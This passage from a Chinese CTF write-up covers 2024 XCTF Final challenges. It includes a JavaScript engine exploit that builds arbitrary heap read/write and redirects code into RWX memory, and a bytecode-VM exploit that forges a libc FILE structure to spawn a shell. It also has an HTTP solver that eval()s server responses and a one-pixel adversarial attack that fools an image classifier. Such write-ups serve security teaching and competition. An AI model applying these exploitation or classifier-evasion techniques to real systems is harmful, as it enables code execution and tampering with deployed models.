heap_addr = (heap_higher32 << 32n) | heap_lower32;
console.log("[*] heap address: "+hex(heap_addr));

function set_heap_addr(addr) {
    corrupted_instance.a[0x8ed] = itof(addr);
}

function heap_arb_read(addr) {
    set_heap_addr(addr);
    return BigInt(target_arr[0]) | (BigInt(target_arr[1]) << 32n);
}

js_heap_ptr = heap_arb_read(heap_addr+0x48n)
console.log("[*] js heap ptr: "+hex(js_heap_ptr));
js_heap = heap_arb_read(js_heap_ptr+0x0n);
console.log("[*] js heap address: "+hex(js_heap));

addrof_foo = addrof(foo);
console.log("[*] foo address: "+hex(addrof_foo));

function heap_arb_read32(addr) {
    return heap_arb_read(addr) & 0xffffffffn;
}
foo_code = heap_arb_read32(BigInt(addrof_foo)-1n+js_heap+0xcn);
foo_code = BigInt(foo_code) + js_heap - 0x1n;
console.log("[*] foo code address: "+hex(foo_code));
rwx_addr = heap_arb_read(foo_code+0x14n);
console.log("[*] rwx address: "+hex(rwx_addr));
jmp_addr = rwx_addr + 0x66n;

function arb_write_32(addr, value) {
    set_heap_addr(addr);
    target_arr[0] = value;
}
arb_write_32(foo_code + 0x14n, Number(jmp_addr & 0xffffffffn));
arb_write_32(foo_code + 0x18n, Number(jmp_addr >> 32n));

foo();
```

## bytEc0DeVM

核心： VirtualMachine::Interpret patch 0X124CA -> 90

支持的指令：

```python
CMD           OP
LITERAL       0  push int
LITERAL_ARRAY 1  push size arr
LOAD          2  push *pop
STORE         3  *pop = second_pop
LOAD_LCL      4  push *(pop+R0)
STORE_LCL     5  *(pop+R0) = second_pop
LOAD_ARG      6  push *(pop+R1)
ALLOC         7  push malloc
FREE          8  feee pop
ADD           9  push pop + pop
SUB           10 push second_pop - pop
LESS          11 push second_pop < pop
GREATER       12 push second_pop > pop
NOT           13 push pop == 0
EQUALS        14 push pop == pop
JMP           15 VM_RIP = pop
JMP_IF        16 tmp = pop; if (second_pop) { VM_RIP = tmp }
CALL          17 old_pc = VM_RIP + 1; VM_RIP = pop; push R2; R2 = old_pc; push R0; push R1; push R3; R1 = SP - ? ; R0 = SP + 4; SP = R0 + *RIP
RETURN        18 VM_RIP = R2; *R1 = pop; SP = R1; R3 = R0[-1]; R1 = R0[-2]; R2 = R0[-4]; R0 = R0[-3]
PRINT         19 len = pop; for (int i=0; i<len; i++) { putc(pop); }
PRINT_INT     20 cout << pop;
PRINT_ENDL    21 cout << endl;
```

load 和 store 要加 vm 的偏移，没有限制。VM 的结构体和 libc 对齐，所以似乎有 libc 任意读写

逆完发现是 RW，void 坏 https://github.com/Illation/BytecodeVM

然而所有操作都是 signed int32，程序是 64 位 （libc2.35 0ubuntu3.8）

拿 apple 打：

```python
from pwn import *
def add(addr, fr, to):
    if fr > to:
        offset = 2 ** 32 + (to - fr)
        print(hex(offset))
        flag = 0
        if offset % 2 == 1:
            flag = 1

        return f"""
LITERAL {offset // 2}
LITERAL {(offset // 2) + flag}
LITERAL {addr+0x200ec000-0x10}
LOAD_LCL
ADD
ADD
LITERAL {addr+0x200ec000-0x10}
STORE_LCL
"""
    else:
        offset = (to - fr)

        return f"""
LITERAL {offset}
LITERAL {addr+0x200ec000-0x10}
LOAD_LCL
ADD
LITERAL {addr+0x200ec000-0x10}
STORE_LCL
"""

def write_low(addr, offset):
    assert abs(offset) < 2 ** 32
    if offset < 0:
        offset = 2 ** 32 + offset
    print(hex(offset))
    flag = 0
    if offset % 2 == 1:
        flag = 1

    return f"""
LITERAL {offset // 2}
LITERAL {(offset // 2) + flag}
LITERAL {0x21b680+0x200ec000-0x10}
LOAD_LCL
ADD
ADD
LITERAL {addr+0x200ec000-0x10}
STORE_LCL
"""

def write_high(addr, offset):
    assert abs(offset) < 2 ** 32
    if offset < 0:
        offset = 2 ** 32 + offset
    print(hex(offset))
    flag = 0
    if offset % 2 == 1:
        flag = 1

    return f"""
LITERAL {offset // 2}
LITERAL {(offset // 2) + flag}
LITERAL {0x21b680+4+0x200ec000-0x10}
LOAD_LCL
ADD
ADD
LITERAL {addr+0x200ec000-0x10}
STORE_LCL
"""

code = ""
code += add(0x21b6a0+0x0, 0xfbad2086, u32(b'  sh'))
code += add(0x21b6a0+0x4, 0, u8(b';'))

code += write_low(0x21b6a0+0x28, -0x1ca930)
code += write_high(0x21b6a0+0x28+4, 0)

code += write_low(0x21b6a0+0xa0, -0x10)
code += write_high(0x21b6a0+0xa4, 0)

off = 0x88
code += write_low(0x21b6a0+off, 0x100+8*5)
code += write_high(0x21b6a0+off+4, 0)

off = 0xd0
code += write_low(0x21b6a0+off, 0x28-0x68)
code += write_high(0x21b6a0+off+4, 0)

off = 0xd8
code += write_low(0x21b6a0+off, -0x45e0)
code += write_high(0x21b6a0+off+4, 0)

print(code)

with open("1", "w") as f:
    f.write(code)
```

# Misc

## Pretender

套娃题，题目大意是从返回包里解析变量做计算，后台随机概率爆到符合条件的包就进下一轮

跑通一次之后，题目说 flag 就是“来时的路”（每次计算结果 %256）

```python
from pwn import *
import json

# io = remote("")
context.log_level = 'warn'

cookie = {
    "479ee016b9a4955f": "503c3abcf84bc55c",
    "200115c4555237e2": "3cfc5705ea6f8c40",
    "43d35e6c7e6d68cc": "2f4fd7d7573a3dd8",
    "70217c68d86a65d6": "dcdeffb2fe7fea0d",
    "6a5c246f5cdc8a18": "64073e99e8a088bd",
    "cf4e2a945ef9aef6": "c1378fd529dcba99",
    "592bfb6be5ae0b1e": "44a7e5e410f65a60",
    "38f558891fd11967": "34b4e4585625dda0",
    "10bede55a8318a00": "4f7ffe44decd05ef",
    "d0372458199d79d0": "a086042d1142bb02",
    "6cf38e5ebfa1de3e": "8033dd5ab7625628",
    "edc4d1b6ebed4b07": "6238f31302009a71",
    "98f5347e9e9d929a": "c9f58072ca14e9be",
    "70baf3862884d3d8": "b49b1c87c92a97fe",
    "e8612a1662a15d35": "27deb8e1f0379006",
    "85efc6b040be91c9": "3ef75d6223bd1c85",
    "03b59575131287c7": "121a257f0e6a7887",
    "41924345f71813b1": "899d56ddcdf8b35d",
    "3949a01dc6a8bea7": "4b68a36e7d3b1331",
    "d705364c0831ef44": "17f0ab2d053ca43b",
    "7db31ea3e0da0082": "35b64255a039b766",
    "a07c68a81c444b85": "4917ce5b81069f0f",
    "e668ad59f6cd542a": "865d0fdacd04f10c",
    "e7d56517bfbbec8e": "eb9838ac5161d928",
    "76b1f80ea9466a73": "c9a76b9a18c6b9ee",
    "ccf5daff0abff733": "3375fbf78ba1541b",
    "ad2ce7be8730d240": "c11071075bd4d883",
    "de9371f1b8113be7": "56f94331bec22356",
    "b8caf95607d6a3f9": "070d4805af542d1d"
}
# print(json.dumps(cookie, indent=4))
# getheader = "/?answer="
def make_header(num):
    req = b"GET /?answer=" + str(num).encode() + b" HTTP/1.1\r\n"
    req += b"Cookie: " + "; ".join(map(lambda k: f"{k[0]}={k[1]}", cookie.items())).encode() + b"\r\n"
    # req += b"Connection: keep-alive\r\n"
    return req
# print(make_header("111"))
def make_req(num):
    io = remote("173.30.12.56", 10810)
    io.sendline(make_header(num))
    aa = io.recvall()
    io.close()
    return aa

# ans = 0
# PATTERN = re.compile(rb"euqation ([0-9]+):\s*<\/p><p>(.*?)<\/p>")
# PATTERN_2 = re.compile(rb"\{([0-9]+):([0-9]+):pos\}")
# PATTERN_3 = re.compile(rb"Set-Cookie: ([0-9a-f]+)=([0-9a-f]+)")
# for i in range(111):

#     result = make_req(ans)
#     if b"Set-Cookie" in result:
#         tmp = PATTERN_3.search(result)
#         key = tmp.group(1).decode()
#         value = tmp.group(2).decode()
#         cookie[key] = value
#         print(f"[+] new cookie {key} => {value}")
#         print(json.dumps(cookie, indent=4))
#         # break
#     tmp = PATTERN.search(result)
#     state = tmp.group(1)
#     question = tmp.group(2)
#     question = question.strip().strip(b"?").strip().strip(b"=")
#     # print(state, question)
#     tmp = PATTERN_2.findall(result)
#     # print(tmp)
#     for value, key in tmp:
#         question = question.replace(b"$"+key+b"$", value)
#     # print(question)
#     ans = eval(question)
#     # print(ans)
#     print(f"[+] {state} {ans}")

#     # print(make_req(ans))
def make_template(question, s):
    tmp = PATTERN_2.search(s)
    return question.replace(b"$"+tmp.group(2)+b"$", tmp.group(1))

import base64
func_mp = {
    "hex": lambda x: bytes.fromhex(x.decode()),
    "base64": base64.b64decode
}
print(make_req(0).decode())
ans = 0
PATTERN = re.compile(rb"euqation ([0-9]+):\s*<\/p><p>(.*?)<\/p>")
PATTERN_2 = re.compile(rb"\{([0-9]+):([0-9]+):pos\}")
PATTERN_3 = re.compile(rb"Set-Cookie: ([0-9a-f]+)=([0-9a-f]+)")
PATTERN_4 = re.compile(rb"\{(.*?):(.*?)\}")
PATTERN_5 = re.compile(rb"euqation ([0-9]+):\s*(.*?)= \?")
# for i in range(111):
#     result = make_req(ans)
#     if b"Set-Cookie" in result:
#         tmp = PATTERN_3.search(result)
#         key = tmp.group(1).decode()
#         value = tmp.group(2).decode()
#         cookie[key] = value
#         print(f"[+] new cookie {key} => {value}")
#         print(json.dumps(cookie, indent=4))
#         # break
#     tmp = PATTERN.search(result)
#     state = tmp.group(1)
#     question = tmp.group(2)
#     question = question.strip().strip(b"?").strip().strip(b"=")
#     # print(state, question)

#     tmp = PATTERN_4.findall(result)
#     # print(tmp)
#     for value, func in tmp:
#         value = func_mp[func.decode()](value)
#         while xx := PATTERN_4.search(value):
#             if xx.group(2).decode() not in func_mp:
#                 break
#             value = func_mp[xx.group(2).decode()](xx.group(1))
#             if isinstance(value, str):
#                 value = value.encode()
#         print(value)
#         question = make_template(question, value)
#     # print(question)
#     # break

#     # for value, key in tmp:
#     #     question = question.replace(b"$"+key+b"$", value)
#     # # print(question)
#     ans = eval(question)
#     # # print(ans)
#     print(f"[+] {state} {ans}")

for i in range(10000):
    result = make_req(ans)
    print(result)
    if b"Set-Cookie" in result:
        tmp = PATTERN_3.search(result)
        key = tmp.group(1).decode()
        value = tmp.group(2).decode()
        cookie[key] = value
        print(f"[+] new cookie {key} => {value}")
        print(json.dumps(cookie, indent=4))
        # break

    tmp = PATTERN_5.search(result)
    state = tmp.group(1)
    ans = eval(tmp.group(2))
    print(f"[+] {state} {ans}")

```

## Cain's Dog

one pixel attack

https://adversarial-attacks-pytorch.readthedocs.io/en/latest/attacks.html#module-torchattacks.attacks.onepixel

需要把 `torchattack/attacks/onepixel.py` 的 L115
和 L117 的条件改改成

```python
def _attack_success(self, image, label, delta):
    adv_image = self._perturb(image, delta)  # Single delta
    prob = self._get_prob(adv_image)
    return (prob[0][0] > 0.92)
```

step 和 popsize 要调大，尤其是 step 要调大

```python
import numpy as np
import torch
import torch.nn as nn
from torch.nn import functional as F
from torchvision.models import resnet34
from PIL import Image
import torchattacks

model = resnet34()
model.fc = nn.Linear(model.fc.in_features, 2)
model.load_state_dict(torch.load('model.pth', map_location='cpu'))
model.eval()

ori = np.array(Image.open("Cain's_dog.png"))
images = torch.tensor(ori.transpose(2, 0, 1) / 255.0, dtype=torch.float32).unsqueeze(0)
labels = torch.tensor([1], dtype=torch.int)
atk = torchattacks.OnePixel(model, pixels=33, steps=80, popsize=80, inf_batch=128)
print('Begin attack...')
adv_images = atk(images, labels)
print('End attack...')
print(f'{adv_images.shape = }')
print(f'pred = {F.softmax(model(adv_images), dim=-1)}')
adv_images = adv_images.numpy()
# check
num_images = adv_images.shape[0]
for i in range(num_images):
    print(f'{i = }')
    adv_image = adv_images[i].transpose((1, 2, 0))
    adv_image = (255 * adv_image).astype(np.uint8) #  + 1e-12

    outputs = torch.tensor(adv_image.transpose(2, 0, 1) / 255.0, dtype=torch.float32).unsqueeze(0)
    pred = torch.softmax(model(outputs), dim=1)
    print(f'{pred[0][0] = }')
    if pred[0][0] > 0.9:
        print('AOLIGEI!!!')
        Image.fromarray(adv_image).save('attack.png')
```

2024 XCTF 联赛 Final 部分题解

<http://s1um4i.com/2024-XCTF-FINAL/>

###### 作者

S1uM4i

###### 发布于

2024-06-23

###### 更新于

2025-06-01

###### 许可协议

#[Writeup](/tags/Writeup/)
